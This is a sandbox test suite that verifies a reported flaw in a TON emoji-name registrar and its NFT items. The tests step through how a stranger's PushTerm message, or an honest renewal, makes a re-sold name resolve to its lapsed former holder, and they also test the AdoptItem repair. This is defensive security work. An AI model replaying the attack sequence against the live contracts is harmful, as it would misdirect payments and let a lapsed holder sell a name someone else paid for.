// R16D-1 · ADVERSARIAL VERIFICATION — written from scratch, not derived from the
// finder's audit/round16/dns/B_chain.spec.ts.
//
// The claim under test: PushTerm (registrar op 0x28, permissionless) arrives at
// the NFT item flagged `authoritative`, so the item's UpdateExpiry handler skips
// the R12-1 record wipe, and on an item that is NOT from the current issuance
// that turns a fail-safe dark name into one that resolves to a LAPSED holder.
//
// Everything here is a MEASUREMENT: exit codes, get-method reads, and a full
// TEP-81 walk from the real mainnet config-#4 root through production `.ton`
// bytecode into our contracts, using wrappers/tonDnsClient.ts unmodified.
import { describe, it, expect, beforeEach } from 'vitest';
import { Address, Cell, beginCell } from '@ton/core';
import { SandboxContract, TreasuryContract, createShardAccount, internal } from '@ton/sandbox';
import { createHash } from 'node:crypto';
import {
    deployStack, GRAM, GRACE, Stack, exitOf, exitOrRefusal, sigUntil,
    regNameHash, uriSuffixCell,
} from '../../../tests/_fixture';
import {
    commitBody, commitmentHash, revealBody, signAttestationV2,
    setNftCollectionBody, pushTermBody, adoptItemBody, renewV2Body,
    PUSH_TERM_MIN_VALUE, ADOPT_ITEM_MIN_VALUE,
} from '../../../wrappers/EmojiRegistrarV4';
import {
    itemSetRecordBody, transferBody, setMinterBody, applyMinterBody,
    lockHandoverBody, COLLECTION_HANDOVER_TIMELOCK, announceMinterBody } from '../../../wrappers/EmojiNft';
import { walletRecordCell, CATEGORY_WALLET } from '../../../wrappers/EmojiResolverV2';
import { resolve } from '../../../wrappers/tonDnsClient';
import {
    MAINNET_DNS_ACCOUNTS, MAINNET_ROOT, MAINNET_TON_COLLECTION,
    MAINNET_FOUNDATION_ITEM, cells,
} from '../../../tests/fixtures/mainnetDns';

const sha256 = (s: string) => BigInt('0x' + createHash('sha256').update(s, 'utf8').digest('hex'));
const CAT_NEXT_RESOLVER = sha256('dns_next_resolver');
const OP_CHANGE_DNS_RECORD = 0x4eb1f0f9;
const TAG_NEXT_RESOLVER = 0xba93;
const NAME = '\u{1F680}\u{1F319}';           // 🚀🌙
const g = (n: bigint) => (Number(n) / 1e9).toFixed(6);

let s: Stack;
let alice: SandboxContract<TreasuryContract>;
let bob: SandboxContract<TreasuryContract>;
let mallory: SandboxContract<TreasuryContract>;

// ---------------------------------------------------------------- reads
async function itemState(item: Address) {
    const a = await s.bc.runGetMethod(item, 'get_name_record', []);
    const expiresAt = a.stackReader.readNumber();
    const isReserved = a.stackReader.readBoolean();
    const inGrace = a.stackReader.readBoolean();
    const b = await s.bc.runGetMethod(item, 'get_name_data', []);
    b.stackReader.readBigNumber();                       // index
    const owner = b.stackReader.readAddressOpt();
    const c = await s.bc.runGetMethod(item, 'get_records', []);
    const recordCount = c.stackReader.readNumber();
    const dict = c.stackReader.readCellOpt();
    const d = await s.bc.runGetMethod(item, 'get_tier', []);
    d.stackReader.readNumber();                          // emojiCount
    const syncNonce = d.stackReader.readNumber();
    return { expiresAt, isReserved, inGrace, owner, recordCount, dict, syncNonce };
}
async function regRecord(nameHash: bigint) {
    const one = async (m: string) =>
        (await s.bc.runGetMethod(s.registrar, m, [{ type: 'int', value: nameHash } as any]));
    const owner = (await one('ownerOf')).stackReader.readAddressOpt();
    const expiresAt = (await one('expiryOf')).stackReader.readNumber();
    const syncNonce = (await one('syncNonceOf')).stackReader.readNumber();
    return { owner, expiresAt, syncNonce };
}
async function collectionMinter(): Promise<Address> {
    return (await s.bc.runGetMethod(s.collection, 'minter', [])).stackReader.readAddress();
}

// ------------------------------------------------- the walk a wallet performs
/** A GetMethod for wrappers/tonDnsClient.ts backed by this sandbox. */
const client = async (address: string, _m: string,
                      args: { subdomain: Buffer; category: bigint }) => {
    const sub = beginCell().storeBuffer(args.subdomain).endCell();
    const r = await s.bc.runGetMethod(Address.parse(address), 'dnsresolve',
        [{ type: 'slice', cell: sub } as any, { type: 'int', value: args.category } as any]);
    if (r.exitCode !== 0) throw new Error(`exit_code ${r.exitCode}`);
    const bits = Number((r.stack[0] as any).value);
    const e: any = r.stack[1];
    return { bits, data: (e?.type === 'cell' ? e.cell : null) as Cell | null };
};

/** The launch config (docs/LAUNCH_READINESS.md:163, MIGRATION/DRESS REHEARSAL):
 *  the `.ton` parent delegates to the COLLECTION, which routes to the item. */
async function delegateParentToCollection() {
    const owner = Address.parse('EQCdqXGvONLwOr3zCNX5FjapflorB6ZsOdcdfLrjsDLt3Fy9');
    const body = beginCell()
        .storeUint(OP_CHANGE_DNS_RECORD, 32).storeUint(0, 64)
        .storeUint(CAT_NEXT_RESOLVER, 256)
        .storeRef(beginCell().storeUint(TAG_NEXT_RESOLVER, 16).storeAddress(s.collection).endCell())
        .endCell();
    const r = await s.bc.sendMessage(internal({
        from: owner, to: MAINNET_FOUNDATION_ITEM.address, value: GRAM('0.05'), body,
    }));
    const tx = r.transactions.find((t: any) =>
        t.inMessage?.info?.dest?.toString() === MAINNET_FOUNDATION_ITEM.address.toString());
    return (tx?.description as any)?.computePhase?.exitCode;
}

/** `foundation.ton` stands in for `emojiverse.ton`: same code, same collection,
 *  same root — only the label differs. Four hops of production bytecode. */
async function walletWalk(name: string) {
    return resolve(client, MAINNET_ROOT.address.toString(), `${name}.foundation.ton`);
}

// ------------------------------------------------------------- registration
async function register(buyer: SandboxContract<TreasuryContract>, name: string,
                        emojiCount: number, years = 1) {
    const nameHash = regNameHash(name);
    const salt = BigInt('0x' + createHash('sha256')
        .update(name + buyer.address.toString() + s.bc.now).digest('hex').slice(0, 32));
    const content = uriSuffixCell(name);
    await buyer.send({ to: s.registrar, value: GRAM('0.15'),
        body: commitBody(commitmentHash(nameHash, salt, buyer.address)) });
    s.bc.now! += 120;
    const price = (await s.bc.runGetMethod(s.registrar, 'priceRegister',
        [{ type: 'int', value: BigInt(emojiCount) } as any,
         { type: 'int', value: BigInt(years) } as any])).stackReader.readBigNumber();
    const res = await buyer.send({ to: s.registrar, value: price + GRAM('1'),
        body: revealBody({ nameHash, salt, emojiCount, numYears: years, newOwner: buyer.address,
            name, content,
            signature: signAttestationV2(nameHash, emojiCount, content, s.signer.secretKey,
                                         sigUntil(), s.registrar, buyer.address) }) });
    return { nameHash, res, exit: exitOrRefusal(res, s.registrar), item: s.itemAddr(nameHash) };
}

/** Rotate the collection's minter THROUGH THE PRODUCTION PATH: handover locked,
 *  so SetMinter only STAGES and a 48h timelock must elapse before the
 *  permissionless ApplyMinter lands it. No bootstrap shortcut anywhere. */
async function rotateMinterLocked(to: Address) {
    const stage = await s.admin.send({ to: s.collection, value: GRAM('0.3'), body: setMinterBody(to) });
    s.bc.now! += COLLECTION_HANDOVER_TIMELOCK + 10;
    const apply = await mallory.send({ to: s.collection, value: GRAM('0.1'), body: applyMinterBody() });
    return { stageExit: exitOf(stage, s.collection), applyExit: exitOf(apply, s.collection) };
}

beforeEach(async () => {
    s = await deployStack({ fund: '150' });
    alice = await s.bc.treasury('alice');
    bob = await s.bc.treasury('bob');
    mallory = await s.bc.treasury('mallory');
    await s.admin.send({ to: s.registrar, value: GRAM('0.2'), body: setNftCollectionBody(s.collection) });
    // R24-4: staging is only half the wiring — the collection must acknowledge.
    await s.admin.send({ to: s.collection, value: GRAM('0.2'), body: announceMinterBody() });
    // production posture: pull the one-way handover lock immediately after wiring
    await s.admin.send({ to: s.collection, value: GRAM('0.1'), body: lockHandoverBody() });
    for (const a of MAINNET_DNS_ACCOUNTS) {
        const { code, data } = cells(a);
        await s.bc.setShardAccount(a.address, createShardAccount({
            address: a.address, code, data, balance: GRAM('100'), workchain: a.address.workChain,
        }));
    }
});

// ===========================================================================
describe('V0 · control — the chain a real wallet walks, honest name', () => {
    it('root -> .ton coll -> parent item -> OUR collection -> the name item', async () => {
        expect(await delegateParentToCollection()).toBe(0);
        const { item } = await register(alice, NAME, 2);
        await alice.send({ to: item, value: GRAM('0.2'),
            body: itemSetRecordBody({ category: CATEGORY_WALLET, record: walletRecordCell(alice.address) }) });

        const r = await walletWalk(NAME);
        console.log(`[V0] hops: ${r.hops.map(h => `${h.resolver.slice(0, 8)}..(${h.resolvedBits}b,${h.record})`).join(' -> ')}`);
        console.log(`[V0] resolved address = ${r.address?.toString()} (alice = ${alice.address.toString()})`);
        expect(r.ok, r.reason).toBe(true);
        expect(r.hops).toHaveLength(5);
        expect(r.hops[0].resolver).toBe(MAINNET_ROOT.address.toString());
        expect(r.hops[1].resolver).toBe(MAINNET_TON_COLLECTION.address.toString());
        expect(r.hops[2].resolver).toBe(MAINNET_FOUNDATION_ITEM.address.toString());
        expect(r.hops[3].resolver).toBe(s.collection.toString());
        expect(r.hops[4].resolver).toBe(item.toString());
        expect(r.address!.toString()).toBe(alice.address.toString());
    });
});

// ===========================================================================
describe('V1 · can the precondition be built WITHOUT test-only shortcuts?', () => {
    it('the divergence needs the minter rotated away ACROSS a re-registration and then BACK', async () => {
        expect(await delegateParentToCollection()).toBe(0);
        const { item, nameHash } = await register(alice, NAME, 2);
        await alice.send({ to: item, value: GRAM('0.2'),
            body: itemSetRecordBody({ category: CATEGORY_WALLET, record: walletRecordCell(alice.address) }) });
        const a0 = await itemState(item);
        console.log(`[V1] alice: expiresAt=${a0.expiresAt} nonce=${a0.syncNonce} records=${a0.recordCount}`);

        // --- the name lapses completely
        s.bc.now = a0.expiresAt + GRACE + 10;
        const dark0 = await walletWalk(NAME);
        console.log(`[V1] fully lapsed -> ok=${dark0.ok} reason=${dark0.reason} ` +
            `lastHopBits=${dark0.hops[dark0.hops.length - 1].resolvedBits}`);
        expect(dark0.ok).toBe(false);

        // --- minter rotated away, THROUGH THE 48h TIMELOCK (production posture)
        const rot1 = await rotateMinterLocked(mallory.address);
        console.log(`[V1] rotate away: stage exit ${rot1.stageExit}, apply exit ${rot1.applyExit}, ` +
            `minter now ${(await collectionMinter()).toString().slice(0, 10)}..`);
        expect((await collectionMinter()).toString()).toBe(mallory.address.toString());

        // --- bob buys the lapsed name at the SAME registrar. It still works.
        const bobBefore = await bob.getBalance();
        const r = await register(bob, NAME, 2);
        const bobPaid = bobBefore - (await bob.getBalance());
        const reg = await regRecord(nameHash);
        const it0 = await itemState(item);
        console.log(`[V1] bob paid ${g(bobPaid)} GRAM, registrar exit ${r.exit}; ` +
            `registry owner=${reg.owner!.equals(bob.address) ? 'BOB' : reg.owner!.toString()} ` +
            `nonce=${reg.syncNonce} exp=${reg.expiresAt}`);
        console.log(`[V1] item still: owner=${it0.owner!.equals(alice.address) ? 'ALICE' : it0.owner!.toString()} ` +
            `nonce=${it0.syncNonce} exp=${it0.expiresAt} records=${it0.recordCount} inGrace=${it0.inGrace}`);
        expect(r.exit, 'the registrar accepts and charges bob').toBe(0);
        expect(reg.owner!.toString()).toBe(bob.address.toString());
        expect(it0.owner!.toString()).toBe(alice.address.toString());
        expect(it0.recordCount).toBe(1);
        expect(it0.syncNonce).not.toBe(reg.syncNonce);

        // --- CONTROL: with the minter still rotated away, PushTerm is INERT.
        const inert = await mallory.send({ to: s.registrar,
            value: PUSH_TERM_MIN_VALUE + GRAM('0.05'), body: pushTermBody(nameHash) });
        const afterInert = await itemState(item);
        console.log(`[V1] PushTerm while minter is still away -> registrar ${exitOf(inert, s.registrar)}, ` +
            `collection ${exitOf(inert, s.collection)}, item ${exitOf(inert, item)}; ` +
            `item exp unchanged=${afterInert.expiresAt === it0.expiresAt}`);
        expect(exitOf(inert, s.registrar)).toBe(0);
        expect(exitOf(inert, s.collection), 'collection refuses a non-minter UpdateExpiryReq').not.toBe(0);
        expect(exitOf(inert, item), 'the item is never reached').toBeUndefined();
        expect(afterInert.expiresAt).toBe(it0.expiresAt);
        const stillDark = await walletWalk(NAME);
        expect(stillDark.ok, 'and the name is still dark').toBe(false);

        // --- the operator restores the minter (again through the 48h timelock)
        const rot2 = await rotateMinterLocked(s.registrar);
        console.log(`[V1] rotate back: stage ${rot2.stageExit}, apply ${rot2.applyExit}, ` +
            `minter = registrar: ${(await collectionMinter()).equals(s.registrar)}`);
        expect((await collectionMinter()).toString()).toBe(s.registrar.toString());

        // --- ARMED. One permissionless message from a stranger.
        const before = await mallory.getBalance();
        const push = await mallory.send({ to: s.registrar,
            value: PUSH_TERM_MIN_VALUE + GRAM('0.05'), body: pushTermBody(nameHash) });
        const cost = before - (await mallory.getBalance());
        const it1 = await itemState(item);
        console.log(`[V1] PushTerm by a STRANGER, cost ${g(cost)} GRAM -> registrar ` +
            `${exitOf(push, s.registrar)}, collection ${exitOf(push, s.collection)}, item ${exitOf(push, item)}`);
        console.log(`[V1] item now: owner=${it1.owner!.equals(alice.address) ? 'ALICE' : 'other'} ` +
            `exp ${it0.expiresAt} -> ${it1.expiresAt} (registry ${reg.expiresAt}) ` +
            `inGrace ${it0.inGrace} -> ${it1.inGrace} records=${it1.recordCount}`);
        expect(exitOf(push, item)).toBe(0);
        expect(it1.expiresAt).toBe(reg.expiresAt);
        expect(it1.inGrace).toBe(true);
        expect(it1.recordCount, "alice's record survived the authoritative extension").toBe(1);
        expect(it1.owner!.toString()).toBe(alice.address.toString());

        // --- THE HARM, as a real wallet sees it
        const poisoned = await walletWalk(NAME);
        console.log(`[V1] >>> a wallet resolving ${NAME}.foundation.ton now gets ` +
            `${poisoned.address?.toString()}`);
        console.log(`[V1]     payer / registry owner : ${bob.address.toString()}`);
        console.log(`[V1]     lapsed prior holder    : ${alice.address.toString()}`);
        expect(poisoned.ok, poisoned.reason).toBe(true);
        expect(poisoned.address!.toString()).toBe(alice.address.toString());
        expect(poisoned.address!.toString()).not.toBe(bob.address.toString());
    });
});

// ===========================================================================
describe('V2 · does PushTerm restore the lapsed holder\'s ability to sell?', () => {
    it('AskTransfer 410 before, 0 after — and the registry does NOT follow', async () => {
        const { item, nameHash } = await register(alice, NAME, 2);
        const a0 = await itemState(item);
        s.bc.now = a0.expiresAt + GRACE + 10;
        await rotateMinterLocked(mallory.address);
        await register(bob, NAME, 2);
        await rotateMinterLocked(s.registrar);

        const t0 = await alice.send({ to: item, value: GRAM('0.6'),
            body: transferBody({ newOwner: mallory.address, responseDestination: alice.address,
                                 forwardTonAmount: 0n }) });
        const before = exitOf(t0, item);

        await mallory.send({ to: s.registrar, value: PUSH_TERM_MIN_VALUE + GRAM('0.05'),
            body: pushTermBody(nameHash) });

        const t1 = await alice.send({ to: item, value: GRAM('0.6'),
            body: transferBody({ newOwner: mallory.address, responseDestination: alice.address,
                                 forwardTonAmount: 0n }) });
        const after = exitOf(t1, item);
        const st = await itemState(item);
        const reg = await regRecord(nameHash);
        console.log(`[V2] alice transfers the NFT of a name BOB paid for: before ${before}, after ${after}; ` +
            `item owner now ${st.owner!.equals(mallory.address) ? 'MALLORY' : st.owner!.toString()}, ` +
            `registry owner still ${reg.owner!.equals(bob.address) ? 'BOB' : reg.owner!.toString()} ` +
            `(F-12 dropped the relay: item nonce ${st.syncNonce} vs record ${reg.syncNonce})`);
        expect(before).toBe(410);
        expect(after).toBe(0);
        expect(st.owner!.toString()).toBe(mallory.address.toString());
        expect(reg.owner!.toString()).toBe(bob.address.toString());
    });
});

// ===========================================================================
describe('V3 · self-healing — AdoptItem is the designed repair', () => {
    it('AdoptItem wipes and rebinds, is permissionless, and still works after the sale', async () => {
        expect(await delegateParentToCollection()).toBe(0);
        const { item, nameHash } = await register(alice, NAME, 2);
        await alice.send({ to: item, value: GRAM('0.2'),
            body: itemSetRecordBody({ category: CATEGORY_WALLET, record: walletRecordCell(alice.address) }) });
        const a0 = await itemState(item);
        s.bc.now = a0.expiresAt + GRACE + 10;
        await rotateMinterLocked(mallory.address);
        await register(bob, NAME, 2);
        await rotateMinterLocked(s.registrar);

        // attacker front-runs
        await mallory.send({ to: s.registrar, value: PUSH_TERM_MIN_VALUE + GRAM('0.05'),
            body: pushTermBody(nameHash) });
        const poisoned = await walletWalk(NAME);
        expect(poisoned.address!.toString()).toBe(alice.address.toString());

        // alice cashes out to an innocent buyer
        await alice.send({ to: item, value: GRAM('0.6'),
            body: transferBody({ newOwner: mallory.address, responseDestination: alice.address,
                                 forwardTonAmount: 0n }) });

        // bob (who has every incentive) adopts
        const bBal = await bob.getBalance();
        const ad = await bob.send({ to: s.registrar, value: ADOPT_ITEM_MIN_VALUE + GRAM('0.1'),
            body: adoptItemBody(nameHash) });
        const adoptCost = bBal - (await bob.getBalance());
        const st = await itemState(item);
        const healed = await walletWalk(NAME);
        console.log(`[V3] bob's AdoptItem cost ${g(adoptCost)} GRAM -> registrar ${exitOf(ad, s.registrar)}, ` +
            `item ${exitOf(ad, item)}; owner now ${st.owner!.equals(bob.address) ? 'BOB' : st.owner!.toString()}, ` +
            `records=${st.recordCount}, walk ok=${healed.ok} (${healed.reason ?? healed.address})`);
        expect(exitOf(ad, item)).toBe(0);
        expect(st.owner!.toString()).toBe(bob.address.toString());
        expect(st.recordCount).toBe(0);
        expect(healed.ok, 'and the name no longer answers with a wallet').toBe(false);

        // a replay is refused (idempotent)
        const again = await bob.send({ to: s.registrar, value: ADOPT_ITEM_MIN_VALUE + GRAM('0.1'),
            body: adoptItemBody(nameHash) });
        console.log(`[V3] AdoptItem replay -> item exit ${exitOf(again, item)} (421 = already in sync)`);
        expect(exitOf(again, item)).toBe(421);
    });

    it('AdoptItem BEFORE anyone pushes leaves nothing to exploit', async () => {
        const { item, nameHash } = await register(alice, NAME, 2);
        await alice.send({ to: item, value: GRAM('0.2'),
            body: itemSetRecordBody({ category: CATEGORY_WALLET, record: walletRecordCell(alice.address) }) });
        const a0 = await itemState(item);
        s.bc.now = a0.expiresAt + GRACE + 10;
        await rotateMinterLocked(mallory.address);
        await register(bob, NAME, 2);
        await rotateMinterLocked(s.registrar);

        await bob.send({ to: s.registrar, value: ADOPT_ITEM_MIN_VALUE + GRAM('0.1'),
            body: adoptItemBody(nameHash) });
        const st0 = await itemState(item);
        const push = await mallory.send({ to: s.registrar, value: PUSH_TERM_MIN_VALUE + GRAM('0.05'),
            body: pushTermBody(nameHash) });
        const st1 = await itemState(item);
        console.log(`[V3b] adopt-first: owner=${st0.owner!.equals(bob.address) ? 'BOB' : '??'} records=${st0.recordCount}; ` +
            `then PushTerm -> item exit ${exitOf(push, item)}, records=${st1.recordCount}`);
        expect(st0.owner!.toString()).toBe(bob.address.toString());
        expect(st0.recordCount).toBe(0);
        expect(st1.recordCount).toBe(0);
    });
});

// ===========================================================================
describe('V4 · the legitimate PushTerm must keep working (no over-fix)', () => {
    it('R13X-1 heal on an IN-STEP item: renewal term lands and records survive', async () => {
        const { item, nameHash } = await register(alice, NAME, 2);
        await alice.send({ to: item, value: GRAM('0.2'),
            body: itemSetRecordBody({ category: CATEGORY_WALLET, record: walletRecordCell(alice.address) }) });
        const a0 = await itemState(item);
        const reg = await regRecord(nameHash);
        console.log(`[V4] in step: item nonce ${a0.syncNonce} == record nonce ${reg.syncNonce}`);
        expect(a0.syncNonce).toBe(reg.syncNonce);

        const push = await mallory.send({ to: s.registrar, value: PUSH_TERM_MIN_VALUE + GRAM('0.05'),
            body: pushTermBody(nameHash) });
        const a1 = await itemState(item);
        console.log(`[V4] PushTerm on an in-step live name -> item exit ${exitOf(push, item)}, ` +
            `records ${a0.recordCount} -> ${a1.recordCount}, exp ${a0.expiresAt} -> ${a1.expiresAt}`);
        expect(a1.recordCount).toBe(1);
        expect(a1.expiresAt).toBe(a0.expiresAt);
    });
});

// ===========================================================================
describe('V5 · the OTHER divergence routes do not produce this state', () => {
    it('a name registered before SetNftCollection has no item to poison', async () => {
        // fresh stack with NO collection wired at registration time
        s = await deployStack({ fund: '150' });
        alice = await s.bc.treasury('alice');
        bob = await s.bc.treasury('bob');
        mallory = await s.bc.treasury('mallory');
        const { item, nameHash } = await register(alice, NAME, 2);
        await s.admin.send({ to: s.registrar, value: GRAM('0.2'), body: setNftCollectionBody(s.collection) });
        // R24-4: staging is only half the wiring — the collection must acknowledge.
        await s.admin.send({ to: s.collection, value: GRAM('0.2'), body: announceMinterBody() });
        const push = await mallory.send({ to: s.registrar, value: PUSH_TERM_MIN_VALUE + GRAM('0.05'),
            body: pushTermBody(nameHash) });
        const acc = await s.bc.getContract(item);
        console.log(`[V5] deploy-window cohort: collection exit ${exitOf(push, s.collection)}, ` +
            `item exit ${exitOf(push, item)}, item account state = ${acc.accountState?.type ?? 'none'}`);
        expect(exitOf(push, s.collection)).toBe(0);
        // nothing to resurrect: the item was never deployed, so there is no owner
        // and no record for an authoritative extension to un-mask.
        expect(acc.accountState?.type === 'active').toBe(false);
    });

    it('the registrar cannot be re-pointed at another collection once names exist', async () => {
        const { nameHash } = await register(alice, NAME, 2);
        const r = await s.admin.send({ to: s.registrar, value: GRAM('0.2'),
            body: setNftCollectionBody(mallory.address) });
        console.log(`[V5] SetNftCollection repoint with names present -> registrar exit ` +
            `${exitOf(r, s.registrar)} (V7-18b)`);
        expect(exitOf(r, s.registrar)).not.toBe(0);
        expect(nameHash).toBeGreaterThan(0n);
    });
});

// ===========================================================================
describe('V6 · is PushTerm even required? the honest triggers', () => {
    it('bob RENEWING HIS OWN NAME resurrects alice with no attacker in the loop', async () => {
        expect(await delegateParentToCollection()).toBe(0);
        const { item, nameHash } = await register(alice, NAME, 2);
        await alice.send({ to: item, value: GRAM('0.2'),
            body: itemSetRecordBody({ category: CATEGORY_WALLET, record: walletRecordCell(alice.address) }) });
        const a0 = await itemState(item);
        s.bc.now = a0.expiresAt + GRACE + 10;
        await rotateMinterLocked(mallory.address);
        await register(bob, NAME, 2);
        await rotateMinterLocked(s.registrar);
        expect((await walletWalk(NAME)).ok, 'still dark before any trigger').toBe(false);

        // NOT PushTerm. The single most ordinary paid op in the system, sent by
        // the person who actually owns the name.
        const price = (await s.bc.runGetMethod(s.registrar, 'priceRenew',
            [{ type: 'int', value: 2n } as any, { type: 'int', value: 1n } as any]))
            .stackReader.readBigNumber();
        const r = await bob.send({ to: s.registrar, value: price + GRAM('1'),
            body: renewV2Body({ nameHash, numYears: 1 }) });
        const st = await itemState(item);
        const walk = await walletWalk(NAME);
        console.log(`[V6] bob renews his own name for ${g(price)} GRAM -> registrar ` +
            `${exitOrRefusal(r, s.registrar)}, item ${exitOf(r, item)}; ` +
            `item exp ${a0.expiresAt} -> ${st.expiresAt}, inGrace=${st.inGrace}, records=${st.recordCount}`);
        console.log(`[V6] >>> the name now resolves to ` +
            `${walk.address?.toString() === alice.address.toString() ? 'ALICE (the lapsed holder)' : walk.address}`);
        expect(exitOf(r, item)).toBe(0);
        expect(st.recordCount).toBe(1);
        expect(walk.ok).toBe(true);
        expect(walk.address!.toString()).toBe(alice.address.toString());
    });
});

// ===========================================================================
describe('V7 · how thin is the non-adversarial route? mint gas margin', () => {
    it('measures what actually reaches the item on a re-issue mint', async () => {
        const { item } = await register(alice, NAME, 2);
        const a0 = await itemState(item);
        s.bc.now = a0.expiresAt + GRACE + 10;
        const r = await register(bob, NAME, 2);
        let toCollection = 0n, toItem = 0n, itemGas = 0n;
        for (const t of r.res.transactions as any[]) {
            for (const m of t.outMessages.values()) {
                if (m.info?.dest?.toString() === s.collection.toString()) toCollection = m.info.value?.coins ?? 0n;
                if (m.info?.dest?.toString() === item.toString()) toItem = m.info.value?.coins ?? 0n;
            }
            if (t.inMessage?.info?.dest?.toString() === item.toString()) {
                itemGas = (t.description as any)?.computePhase?.gasFees ?? 0n;
            }
        }
        const st = await itemState(item);
        console.log(`[V7] re-issue mint: registrar -> collection ${g(toCollection)} GRAM, ` +
            `collection -> item ${g(toItem)} GRAM, item gas ${g(itemGas)} GRAM, ` +
            `margin x${(Number(toItem) / Math.max(Number(itemGas), 1)).toFixed(1)}`);
        expect(st.owner!.toString()).toBe(bob.address.toString());
    });
});
